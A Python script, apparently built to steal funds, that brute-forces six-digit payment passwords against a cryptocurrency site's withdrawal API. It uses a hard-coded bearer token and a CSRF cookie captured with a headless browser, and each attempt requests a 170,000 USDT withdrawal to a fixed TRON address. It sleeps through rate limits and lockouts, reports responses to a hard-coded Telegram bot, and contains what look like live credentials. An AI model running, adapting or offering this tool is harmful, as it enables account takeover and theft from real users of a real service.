
import requests
import random
import json
import time
import sys
from playwright.sync_api import sync_playwright
    
def genKey():
    number = random.randint(100000, 999999)
    return str(number)

def getKeysFile(filename):
    try:
        with open(filename, 'r') as file:
            return file.read().split()
    except Exception as e:
        raise(e)
    
def telegram(result:str):
    TOKEN = "9132282870:AAFz--gpUm2xp3DadDq1Liw_nBHbh83TiE8"
    CHAT_ID = "7392182547"

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data)


def get_cookie_header(url):
    with sync_playwright() as p:
        browser = p.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage"],
        )
        context = browser.new_context()
        page = context.new_page()
        page.goto(url, wait_until="networkidle")
        cookies = context.cookies()
        browser.close()
    return {c["name"]: c["value"] for c in cookies}

def req(key: str):
    try:
        url = "https://ethu.cc"
        cookie = get_cookie_header(url)

        token = cookie["XSRF-TOKEN"]
        withdraw = f"{url}/api/v1/withdrawal/apply"

        headers = {
            "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
            "origin": "https://ethu.cc",
            "referer": "https://ethu.cc/app/withdrawal",
            "authorization": "Bearer 8030|8gp0ZVIOtgbaIWJZhfsPt9Ne807cR8bkJXYB4ax0a8c50ce1",
            "x-csrf-token": token,
        }

        payload = {
            "network": "tron",
            "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
            "amount_usdt": "170000",
            "payment_password": key
        }
        
        response = requests.post(withdraw, json=payload, headers=headers, cookies=cookie, timeout=10)

        print(f"{response.text} {key}")
        return response.text
    except Exception as e:
        print(e)
        return None
        

def isNotExistKey(key, keys: set):
    if key not in keys: return True
    return False

def addKey(key, keys: set):
    keys.add(key)

def run(key, keys):
    timeout = random.randint(2, 5)
    if isNotExistKey(key, keys):
        response = req(key)
        message = json.loads(response)["message"]
        if response is None:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return False
        elif message == "Too Many Attempts.":
            time.sleep(timeout)
            return False
        elif message == "auth.errors.paymentPasswordLocked":
            time.sleep(300)
            return False
        else:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return True
        

keys = set()

try:
    keysfile = getKeysFile(sys.argv[1])
    i = 0
    while(i < len(keysfile)):
        limit = run(keysfile[i], keys)
        if limit: i += 1
except Exception as e:
    print(e)

